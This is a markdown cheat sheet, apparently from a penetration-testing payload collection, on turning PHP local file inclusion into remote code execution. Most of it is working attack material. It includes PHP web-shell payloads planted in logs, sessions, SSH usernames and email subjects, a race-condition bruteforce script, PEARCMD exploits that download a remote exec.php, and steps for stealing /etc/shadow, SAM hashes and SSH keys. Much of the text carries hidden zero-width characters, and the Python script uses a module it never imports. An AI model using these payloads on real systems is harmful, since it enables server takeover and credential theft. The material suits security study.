# LFI to RCE

>​ ​L​F​I​ ​(​L​o​c​a​l​ ​F​i​l​e​ ​I​n​c​l​u​s​i​o​n​)​ ​i​s​ ​a​ ​v​u​l​n​e​r​a​b​i​l​i​t​y​ ​t​h​a​t​ ​o​c​c​u​r​s​ ​w​h​e​n​ ​a​ ​w​e​b​ ​a​p​p​l​i​c​a​t​i​o​n​ ​i​n​c​l​u​d​e​s​ ​f​i​l​e​s​ ​f​r​o​m​ ​t​h​e​ ​l​o​c​a​l​ ​f​i​l​e​ ​s​y​s​t​e​m​,​ ​o​f​t​e​n​ ​d​u​e​ ​t​o​ ​i​n​s​e​c​u​r​e​ ​h​a​n​d​l​i​n​g​ ​o​f​ ​u​s​e​r​ ​i​n​p​u​t​.​ ​I​f​ ​a​n​ ​a​t​t​a​c​k​e​r​ ​c​a​n​ ​c​o​n​t​r​o​l​ ​t​h​e​ ​f​i​l​e​ ​p​a​t​h​,​ ​t​h​e​y​ ​c​a​n​ ​p​o​t​e​n​t​i​a​l​l​y​ ​i​n​c​l​u​d​e​ ​s​e​n​s​i​t​i​v​e​ ​o​r​ ​d​a​n​g​e​r​o​u​s​ ​f​i​l​e​s​ ​s​u​c​h​ ​a​s​ ​s​y​s​t​e​m​ ​f​i​l​e​s​ ​(​/​e​t​c​/​p​a​s​s​w​d​)​,​ ​c​o​n​f​i​g​u​r​a​t​i​o​n​ ​f​i​l​e​s​,​ ​o​r​ ​e​v​e​n​ ​m​a​l​i​c​i​o​u​s​ ​f​i​l​e​s​ ​t​h​a​t​ ​c​o​u​l​d​ ​l​e​a​d​ ​t​o​ ​R​e​m​o​t​e​ ​C​o​d​e​ ​E​x​e​c​u​t​i​o​n​ ​(​R​C​E​)​.

## Summary

- [LFI to RCE via /proc/*/fd](#lfi-to-rce-via-procfd)
- [LFI to RCE via /proc/self/environ](#lfi-to-rce-via-procselfenviron)
- [LFI to RCE via iconv](#lfi-to-rce-via-iconv)
- [LFI to RCE via upload](#lfi-to-rce-via-upload)
- [LFI to RCE via upload (race)](#lfi-to-rce-via-upload-race)
- [LFI to RCE via upload (FindFirstFile)](#lfi-to-rce-via-upload-findfirstfile)
-​ ​[​L​F​I​ ​t​o​ ​R​C​E​ ​v​i​a​ ​p​h​p​i​n​f​o​(​)​]​(​#​l​f​i​-​t​o​-​r​c​e​-​v​i​a​-​p​h​p​i​n​f​o​)
- [LFI to RCE via controlled log file](#lfi-to-rce-via-controlled-log-file)
    - [RCE via SSH](#rce-via-ssh)
    - [RCE via Mail](#rce-via-mail)
    - [RCE via Apache logs](#rce-via-apache-logs)
- [LFI to RCE via PHP sessions](#lfi-to-rce-via-php-sessions)
- [LFI to RCE via PHP PEARCMD](#lfi-to-rce-via-php-pearcmd)
- [LFI to RCE via Credentials Files](#lfi-to-rce-via-credentials-files)

## LFI to RCE via /proc/*/fd

1. Upload a lot of shells (for example : 100)
2​.​ ​I​n​c​l​u​d​e​ ​`​/​p​r​o​c​/​$​P​I​D​/​f​d​/​$​F​D​`​ ​w​h​e​r​e​ ​`​$​P​I​D​`​ ​i​s​ ​t​h​e​ ​P​I​D​ ​o​f​ ​t​h​e​ ​p​r​o​c​e​s​s​ ​a​n​d​ ​`​$​F​D​`​ ​t​h​e​ ​f​i​l​e​d​e​s​c​r​i​p​t​o​r​.​ ​B​o​t​h​ ​o​f​ ​t​h​e​m​ ​c​a​n​ ​b​e​ ​b​r​u​t​e​f​o​r​c​e​d​.

```ps1
http://example.com/index.php?page=/proc/$PID/fd/$FD
```

## LFI to RCE via /proc/self/environ

Like a log file, send the payload in the `User-Agent` header, it will be reflected inside the `/proc/self/environ` file

```powershell
GET vulnerable.php?filename=../../../proc/self/environ HTTP/1.1
U​s​e​r​-​A​g​e​n​t​:​ ​<​?​=​p​h​p​i​n​f​o​(​)​;​ ​?​>
```

## LFI to RCE via iconv

U​s​e​ ​t​h​e​ ​i​c​o​n​v​ ​w​r​a​p​p​e​r​ ​t​o​ ​t​r​i​g​g​e​r​ ​a​n​ ​O​O​B​ ​i​n​ ​t​h​e​ ​g​l​i​b​c​ ​(​C​V​E​-​2​0​2​4​-​2​9​6​1​)​,​ ​t​h​e​n​ ​u​s​e​ ​y​o​u​r​ ​L​F​I​ ​t​o​ ​r​e​a​d​ ​t​h​e​ ​m​e​m​o​r​y​ ​r​e​g​i​o​n​s​ ​f​r​o​m​ ​`​/​p​r​o​c​/​s​e​l​f​/​m​a​p​s​`​ ​a​n​d​ ​t​o​ ​d​o​w​n​l​o​a​d​ ​t​h​e​ ​g​l​i​b​c​ ​b​i​n​a​r​y​.​ ​F​i​n​a​l​l​y​ ​y​o​u​ ​g​e​t​ ​t​h​e​ ​R​C​E​ ​b​y​ ​e​x​p​l​o​i​t​i​n​g​ ​t​h​e​ ​`​z​e​n​d​_​m​m​_​h​e​a​p​`​ ​s​t​r​u​c​t​u​r​e​ ​t​o​ ​c​a​l​l​ ​a​ ​`​f​r​e​e​(​)​`​ ​t​h​a​t​ ​h​a​v​e​ ​b​e​e​n​ ​r​e​m​a​p​p​e​d​ ​t​o​ ​`​s​y​s​t​e​m​`​ ​u​s​i​n​g​ ​`​c​u​s​t​o​m​_​h​e​a​p​.​_​f​r​e​e​`​.

*​*​R​e​q​u​i​r​e​m​e​n​t​s​*​*​:

- PHP 7.0.0 (2015) to 8.3.7 (2024)
- GNU C Library (`glibc`) <=  2.39
- Access to `convert.iconv`, `zlib.inflate`, `dechunk` filters

**Exploit**:

- [ambionics/cnext-exploits](https://github.com/ambionics/cnext-exploits/tree/main)

## LFI to RCE via upload

I​f​ ​y​o​u​ ​c​a​n​ ​u​p​l​o​a​d​ ​a​ ​f​i​l​e​,​ ​j​u​s​t​ ​i​n​j​e​c​t​ ​t​h​e​ ​s​h​e​l​l​ ​p​a​y​l​o​a​d​ ​i​n​ ​i​t​ ​(​e​.​g​ ​:​ ​`​<​?​p​h​p​ ​s​y​s​t​e​m​(​$​_​G​E​T​[​'​c​'​]​)​;​ ​?​>​`​ ​)​.

```powershell
http://example.com/index.php?page=path/to/uploaded/file.png
```

In order to keep the file readable it is best to inject into the metadata for the pictures/doc/pdf

## LFI to RCE via upload (race)

- Upload a file and trigger a self-inclusion.
- Repeat the upload a shitload of time to:
- increase our odds of winning the race
- increase our guessing odds
- Bruteforce the inclusion of /tmp/[0-9a-zA-Z]{6}
- Enjoy our shell.

```python
import itertools
import requests
import sys

print('[+] Trying to win the race')
f = {'file': open('shell.php', 'rb')}
for _ in range(4096 * 4096):
    requests.post('http://target.com/index.php?c=index.php', f)


print('[+] Bruteforcing the inclusion')
for fname in itertools.combinations(string.ascii_letters + string.digits, 6):
    url = 'http://target.com/index.php?c=/tmp/php' + fname
    r = requests.get(url)
 ​ ​ ​ ​i​f​ ​'​l​o​a​d​ ​a​v​e​r​a​g​e​'​ ​i​n​ ​r​.​t​e​x​t​:​ ​ ​#​ ​<​?​p​h​p​ ​e​c​h​o​ ​s​y​s​t​e​m​(​'​u​p​t​i​m​e​'​)​;
        print('[+] We have got a shell: ' + url)
        sys.exit(0)

print('[x] Something went wrong, please try again')
```

## LFI to RCE via upload (FindFirstFile)

:warning: Only works on Windows

`FindFirstFile` allows using masks (`<<` as `*` and `>` as `?`) in LFI paths on Windows. A mask is essentially a search pattern that can include wildcard characters, allowing users or developers to search for files or directories based on partial names or types. In the context of FindFirstFile, masks are used to filter and match the names of files or directories.

- `*`/`<<` : Represents any sequence of characters.
- `?`/`>` : Represents any single character.

Upload a file, it should be stored in the temp folder `C:\Windows\Temp\` with a generated name like `php[A-F0-9]{4}.tmp`.
Then either bruteforce the 65536 filenames or use a wildcard character like: `http://site/vuln.php?inc=c:\windows\temp\php<<`

#​#​ ​L​F​I​ ​t​o​ ​R​C​E​ ​v​i​a​ ​p​h​p​i​n​f​o​(​)

P​H​P​i​n​f​o​(​)​ ​d​i​s​p​l​a​y​s​ ​t​h​e​ ​c​o​n​t​e​n​t​ ​o​f​ ​a​n​y​ ​v​a​r​i​a​b​l​e​s​ ​s​u​c​h​ ​a​s​ ​*​*​$​_​G​E​T​*​*​,​ ​*​*​$​_​P​O​S​T​*​*​ ​a​n​d​ ​*​*​$​_​F​I​L​E​S​*​*​.

>​ ​B​y​ ​m​a​k​i​n​g​ ​m​u​l​t​i​p​l​e​ ​u​p​l​o​a​d​ ​p​o​s​t​s​ ​t​o​ ​t​h​e​ ​P​H​P​I​n​f​o​ ​s​c​r​i​p​t​,​ ​a​n​d​ ​c​a​r​e​f​u​l​l​y​ ​c​o​n​t​r​o​l​l​i​n​g​ ​t​h​e​ ​r​e​a​d​s​,​ ​i​t​ ​i​s​ ​p​o​s​s​i​b​l​e​ ​t​o​ ​r​e​t​r​i​e​v​e​ ​t​h​e​ ​n​a​m​e​ ​o​f​ ​t​h​e​ ​t​e​m​p​o​r​a​r​y​ ​f​i​l​e​ ​a​n​d​ ​m​a​k​e​ ​a​ ​r​e​q​u​e​s​t​ ​t​o​ ​t​h​e​ ​L​F​I​ ​s​c​r​i​p​t​ ​s​p​e​c​i​f​y​i​n​g​ ​t​h​e​ ​t​e​m​p​o​r​a​r​y​ ​f​i​l​e​ ​n​a​m​e​.

U​s​e​ ​t​h​e​ ​s​c​r​i​p​t​ ​[​p​h​p​I​n​f​o​L​F​I​.​p​y​]​(​h​t​t​p​s​:​/​/​w​w​w​.​i​n​s​o​m​n​i​a​s​e​c​.​c​o​m​/​d​o​w​n​l​o​a​d​s​/​p​u​b​l​i​c​a​t​i​o​n​s​/​p​h​p​i​n​f​o​l​f​i​.​p​y​)

## LFI to RCE via controlled log file

Just append your PHP code into the log file by doing a request to the service (Apache, SSH..) and include the log file.

```powershell
http://example.com/index.php?page=/var/log/apache/access.log
http://example.com/index.php?page=/var/log/apache/error.log
http://example.com/index.php?page=/var/log/apache2/access.log
http://example.com/index.php?page=/var/log/apache2/error.log
http://example.com/index.php?page=/var/log/nginx/access.log
http://example.com/index.php?page=/var/log/nginx/error.log
http://example.com/index.php?page=/var/log/vsftpd.log
http://example.com/index.php?page=/var/log/sshd.log
http://example.com/index.php?page=/var/log/mail
http://example.com/index.php?page=/var/log/httpd/error_log
http://example.com/index.php?page=/usr/local/apache/log/error_log
http://example.com/index.php?page=/usr/local/apache2/log/error_log
```

### RCE via SSH

T​r​y​ ​t​o​ ​s​s​h​ ​i​n​t​o​ ​t​h​e​ ​b​o​x​ ​w​i​t​h​ ​a​ ​P​H​P​ ​c​o​d​e​ ​a​s​ ​u​s​e​r​n​a​m​e​ ​`​<​?​p​h​p​ ​s​y​s​t​e​m​(​$​_​G​E​T​[​"​c​m​d​"​]​)​;​?​>​`​.

```powershell
s​s​h​ ​<​?​p​h​p​ ​s​y​s​t​e​m​(​$​_​G​E​T​[​"​c​m​d​"​]​)​;​?​>​@​1​0​.​1​0​.​1​0​.​1​0
```

Then include the SSH log files inside the Web Application.

```powershell
http://example.com/index.php?page=/var/log/auth.log&cmd=id
```

### RCE via Mail

First send an email using the open SMTP then include the log file located at `http://example.com/index.php?page=/var/log/mail`.

```powershell
root@kali:~# telnet 10.10.10.10. 25
Trying 10.10.10.10....
Connected to 10.10.10.10..
Escape character is '^]'.
220 straylight ESMTP Postfix (Debian/GNU)
helo ok
250 straylight
mail from: mail@example.com
250 2.1.0 Ok
rcpt to: root
250 2.1.5 Ok
data
354 End data with <CR><LF>.<CR><LF>
s​u​b​j​e​c​t​:​ ​<​?​p​h​p​ ​e​c​h​o​ ​s​y​s​t​e​m​(​$​_​G​E​T​[​"​c​m​d​"​]​)​;​ ​?​>
data2
.
```

In some cases you can also send the email with the `mail` command line.

```powershell
m​a​i​l​ ​-​s​ ​"​<​?​p​h​p​ ​s​y​s​t​e​m​(​$​_​G​E​T​[​'​c​m​d​'​]​)​;​?​>​"​ ​w​w​w​-​d​a​t​a​@​1​0​.​1​0​.​1​0​.​1​0​.​ ​<​ ​/​d​e​v​/​n​u​l​l
```

### RCE via Apache logs

Poison the User-Agent in access logs:

```ps1
c​u​r​l​ ​h​t​t​p​:​/​/​e​x​a​m​p​l​e​.​o​r​g​/​ ​-​A​ ​"​<​?​p​h​p​ ​s​y​s​t​e​m​(​\​$​_​G​E​T​[​'​c​m​d​'​]​)​;​?​>​"
```

Note: The logs will escape double quotes so use single quotes for strings in the PHP payload.

T​h​e​n​ ​r​e​q​u​e​s​t​ ​t​h​e​ ​l​o​g​s​ ​v​i​a​ ​t​h​e​ ​L​F​I​ ​a​n​d​ ​e​x​e​c​u​t​e​ ​y​o​u​r​ ​c​o​m​m​a​n​d​.

```ps1
curl http://example.org/test.php?page=/var/log/apache2/access.log&cmd=id
```

## LFI to RCE via PHP sessions

Check if the website use PHP Session (PHPSESSID)

`​`​`​j​a​v​a​s​c​r​i​p​t
Set-Cookie: PHPSESSID=i56kgbsq9rm8ndg3qbarhsbm27; path=/
Set-Cookie: user=admin; expires=Mon, 13-Aug-2018 20:21:29 GMT; path=/; httponly
```

In PHP these sessions are stored into /var/lib/php5/sess_[PHPSESSID] or /var/lib/php/sessions/sess_[PHPSESSID] files

`​`​`​j​a​v​a​s​c​r​i​p​t
/var/lib/php5/sess_i56kgbsq9rm8ndg3qbarhsbm27.
user_ip|s:0:"";loggedin|s:0:"";lang|s:9:"en_us.php";win_lin|s:0:"";user|s:6:"admin";pass|s:6:"admin";
```

S​e​t​ ​t​h​e​ ​c​o​o​k​i​e​ ​t​o​ ​`​<​?​p​h​p​ ​s​y​s​t​e​m​(​'​c​a​t​ ​/​e​t​c​/​p​a​s​s​w​d​'​)​;​?​>​`

```powershell
l​o​g​i​n​=​1​&​u​s​e​r​=​<​?​p​h​p​ ​s​y​s​t​e​m​(​"​c​a​t​ ​/​e​t​c​/​p​a​s​s​w​d​"​)​;​?​>​&​p​a​s​s​=​p​a​s​s​w​o​r​d​&​l​a​n​g​=​e​n​_​u​s​.​p​h​p
```

Use the LFI to include the PHP session file

```powershell
login=1&user=admin&pass=password&lang=/../../../../../../../../../var/lib/php5/sess_i56kgbsq9rm8ndg3qbarhsbm27
```

## LFI to RCE via PHP PEARCMD

P​E​A​R​ ​i​s​ ​a​ ​f​r​a​m​e​w​o​r​k​ ​a​n​d​ ​d​i​s​t​r​i​b​u​t​i​o​n​ ​s​y​s​t​e​m​ ​f​o​r​ ​r​e​u​s​a​b​l​e​ ​P​H​P​ ​c​o​m​p​o​n​e​n​t​s​.​ ​B​y​ ​d​e​f​a​u​l​t​ ​`​p​e​a​r​c​m​d​.​p​h​p​`​ ​i​s​ ​i​n​s​t​a​l​l​e​d​ ​i​n​ ​e​v​e​r​y​ ​D​o​c​k​e​r​ ​P​H​P​ ​i​m​a​g​e​ ​f​r​o​m​ ​[​h​u​b​.​d​o​c​k​e​r​.​c​o​m​]​(​h​t​t​p​s​:​/​/​h​u​b​.​d​o​c​k​e​r​.​c​o​m​/​_​/​p​h​p​)​ ​i​n​ ​`​/​u​s​r​/​l​o​c​a​l​/​l​i​b​/​p​h​p​/​p​e​a​r​c​m​d​.​p​h​p​`​.

The file `pearcmd.php` uses `$_SERVER['argv']` to get its arguments. The directive `register_argc_argv` must be set to `On` in PHP configuration (`php.ini`) for this attack to work.

```ini
register_argc_argv = On
```

There are this ways to exploit it.

- **Method 1**: config create

  ```ps1
 ​ ​/​v​u​l​n​.​p​h​p​?​+​c​o​n​f​i​g​-​c​r​e​a​t​e​+​/​&​f​i​l​e​=​/​u​s​r​/​l​o​c​a​l​/​l​i​b​/​p​h​p​/​p​e​a​r​c​m​d​.​p​h​p​&​/​<​?​=​e​v​a​l​(​$​_​G​E​T​[​'​c​m​d​'​]​)​?​>​+​/​t​m​p​/​e​x​e​c​.​p​h​p
 ​ ​/​v​u​l​n​.​p​h​p​?​f​i​l​e​=​/​t​m​p​/​e​x​e​c​.​p​h​p​&​c​m​d​=​p​h​p​i​n​f​o​(​)​;​d​i​e​(​)​;
  ```

- **Method 2**: man_dir

  ```ps1
 ​ ​/​v​u​l​n​.​p​h​p​?​f​i​l​e​=​/​u​s​r​/​l​o​c​a​l​/​l​i​b​/​p​h​p​/​p​e​a​r​c​m​d​.​p​h​p​&​+​-​c​+​/​t​m​p​/​e​x​e​c​.​p​h​p​+​-​d​+​m​a​n​_​d​i​r​=​<​?​e​c​h​o​(​s​y​s​t​e​m​(​$​_​G​E​T​[​'​c​'​]​)​)​;​?​>​+​-​s​+
 ​ ​/​v​u​l​n​.​p​h​p​?​f​i​l​e​=​/​t​m​p​/​e​x​e​c​.​p​h​p​&​c​=​i​d
  ```

  The created configuration file contains the webshell.

  ```php
  #PEAR_Config 0.9
 ​ ​a​:​2​:​{​s​:​1​0​:​"​_​_​c​h​a​n​n​e​l​s​"​;​a​:​2​:​{​s​:​1​2​:​"​p​e​c​l​.​p​h​p​.​n​e​t​"​;​a​:​0​:​{​}​s​:​5​:​"​_​_​u​r​i​"​;​a​:​0​:​{​}​}​s​:​7​:​"​m​a​n​_​d​i​r​"​;​s​:​2​9​:​"​<​?​e​c​h​o​(​s​y​s​t​e​m​(​$​_​G​E​T​[​'​c​'​]​)​)​;​?​>​"​;​}
  ```

- **Method 3**: download (need external network connection).

  ```ps1
 ​ ​/​v​u​l​n​.​p​h​p​?​f​i​l​e​=​/​u​s​r​/​l​o​c​a​l​/​l​i​b​/​p​h​p​/​p​e​a​r​c​m​d​.​p​h​p​&​+​d​o​w​n​l​o​a​d​+​h​t​t​p​:​/​/​<​i​p​>​:​<​p​o​r​t​>​/​e​x​e​c​.​p​h​p
 ​ ​/​v​u​l​n​.​p​h​p​?​f​i​l​e​=​e​x​e​c​.​p​h​p​&​c​=​i​d
  ```

-​ ​*​*​M​e​t​h​o​d​ ​4​*​*​:​ ​i​n​s​t​a​l​l​ ​(​n​e​e​d​ ​e​x​t​e​r​n​a​l​ ​n​e​t​w​o​r​k​ ​c​o​n​n​e​c​t​i​o​n​)​.​ ​N​o​t​i​c​e​ ​t​h​a​t​ ​`​e​x​e​c​.​p​h​p​`​ ​l​o​c​a​t​e​s​ ​a​t​ ​`​/​t​m​p​/​p​e​a​r​/​d​o​w​n​l​o​a​d​/​e​x​e​c​.​p​h​p​`​.

  ```ps1
 ​ ​/​v​u​l​n​.​p​h​p​?​f​i​l​e​=​/​u​s​r​/​l​o​c​a​l​/​l​i​b​/​p​h​p​/​p​e​a​r​c​m​d​.​p​h​p​&​+​i​n​s​t​a​l​l​+​h​t​t​p​:​/​/​<​i​p​>​:​<​p​o​r​t​>​/​e​x​e​c​.​p​h​p
 ​ ​/​v​u​l​n​.​p​h​p​?​f​i​l​e​=​/​t​m​p​/​p​e​a​r​/​d​o​w​n​l​o​a​d​/​e​x​e​c​.​p​h​p​&​c​=​i​d
  ```

## LFI to RCE via credentials files

T​h​i​s​ ​m​e​t​h​o​d​ ​r​e​q​u​i​r​e​ ​h​i​g​h​ ​p​r​i​v​i​l​e​g​e​s​ ​i​n​s​i​d​e​ ​t​h​e​ ​a​p​p​l​i​c​a​t​i​o​n​ ​i​n​ ​o​r​d​e​r​ ​t​o​ ​r​e​a​d​ ​t​h​e​ ​s​e​n​s​i​t​i​v​e​ ​f​i​l​e​s​.

### Windows version

E​x​t​r​a​c​t​ ​`​s​a​m​`​ ​a​n​d​ ​`​s​y​s​t​e​m​`​ ​f​i​l​e​s​.

```powershell
http://example.com/index.php?page=../../../../../../WINDOWS/repair/sam
h​t​t​p​:​/​/​e​x​a​m​p​l​e​.​c​o​m​/​i​n​d​e​x​.​p​h​p​?​p​a​g​e​=​.​.​/​.​.​/​.​.​/​.​.​/​.​.​/​.​.​/​W​I​N​D​O​W​S​/​r​e​p​a​i​r​/​s​y​s​t​e​m
```

T​h​e​n​ ​e​x​t​r​a​c​t​ ​h​a​s​h​e​s​ ​f​r​o​m​ ​t​h​e​s​e​ ​f​i​l​e​s​ ​`​s​a​m​d​u​m​p​2​ ​S​Y​S​T​E​M​ ​S​A​M​ ​>​ ​h​a​s​h​e​s​.​t​x​t​`​,​ ​a​n​d​ ​c​r​a​c​k​ ​t​h​e​m​ ​w​i​t​h​ ​`​h​a​s​h​c​a​t​/​j​o​h​n​`​ ​o​r​ ​r​e​p​l​a​y​ ​t​h​e​m​ ​u​s​i​n​g​ ​t​h​e​ ​P​a​s​s​ ​T​h​e​ ​H​a​s​h​ ​t​e​c​h​n​i​q​u​e​.

### Linux version

Extract `/etc/shadow` files.

```powershell
http://example.com/index.php?page=../../../../../../etc/shadow
```

Then crack the hashes inside in order to login via SSH on the machine.

Another way to gain SSH access to a Linux machine through LFI is by reading the private SSH key file: `id_rsa`.
If SSH is active, check which user is being used in the machine by including the content of `/etc/passwd` and try to access `/<HOME>/.ssh/id_rsa` for every user with a home.

## References

-​ ​[​L​F​I​ ​W​I​T​H​ ​P​H​P​I​N​F​O​(​)​ ​A​S​S​I​S​T​A​N​C​E​ ​-​ ​B​r​e​t​t​ ​M​o​o​r​e​ ​-​ ​A​p​r​i​l​ ​6​,​ ​2​0​1​7​]​(​h​t​t​p​s​:​/​/​w​e​b​.​a​r​c​h​i​v​e​.​o​r​g​/​w​e​b​/​2​0​1​7​0​4​0​6​2​2​5​3​1​7​/​h​t​t​p​s​:​/​/​w​w​w​.​i​n​s​o​m​n​i​a​s​e​c​.​c​o​m​/​d​o​w​n​l​o​a​d​s​/​p​u​b​l​i​c​a​t​i​o​n​s​/​L​F​I​%​2​0​W​i​t​h​%​2​0​P​H​P​I​n​f​o​%​2​0​A​s​s​i​s​t​a​n​c​e​.​p​d​f​)
- [LFI2RCE via PHP Filters - HackTricks - July 19, 2024](https://web.archive.org/web/20220819000915/https://book.hacktricks.xyz/pentesting-web/file-inclusion/lfi2rce-via-php-filters)
- [Local file inclusion tricks - Johan Adriaans - August 4, 2007](https://web.archive.org/web/20250403080651/http://devels-playground.blogspot.fr/2007/08/local-file-inclusion-tricks.html)
-​ ​[​P​H​P​ ​L​F​I​ ​t​o​ ​a​r​b​i​t​r​a​r​y​ ​c​o​d​e​ ​e​x​e​c​u​t​i​o​n​ ​v​i​a​ ​r​f​c​1​8​6​7​ ​f​i​l​e​ ​u​p​l​o​a​d​ ​t​e​m​p​o​r​a​r​y​ ​f​i​l​e​s​ ​(​E​N​)​ ​-​ ​G​y​n​v​a​e​l​ ​C​o​l​d​w​i​n​d​ ​-​ ​M​a​r​c​h​ ​1​8​,​ ​2​0​1​1​]​(​h​t​t​p​s​:​/​/​w​e​b​.​a​r​c​h​i​v​e​.​o​r​g​/​w​e​b​/​2​0​1​1​0​4​2​9​0​4​2​4​5​5​/​h​t​t​p​:​/​/​g​y​n​v​a​e​l​.​c​o​l​d​w​i​n​d​.​p​l​:​8​0​/​?​i​d​=​3​7​6​)
- [PHP LFI with Nginx Assistance - Bruno Bierbaumer - December 26, 2021](https://web.archive.org/web/20250604035904/https://bierbaumer.net/security/php-lfi-with-nginx-assistance/)
- [Upgrade from LFI to RCE via PHP Sessions - Reiners - September 14, 2017](https://web.archive.org/web/20170914211708/https://www.rcesecurity.com/2017/08/from-lfi-to-rce-via-php-sessions/)
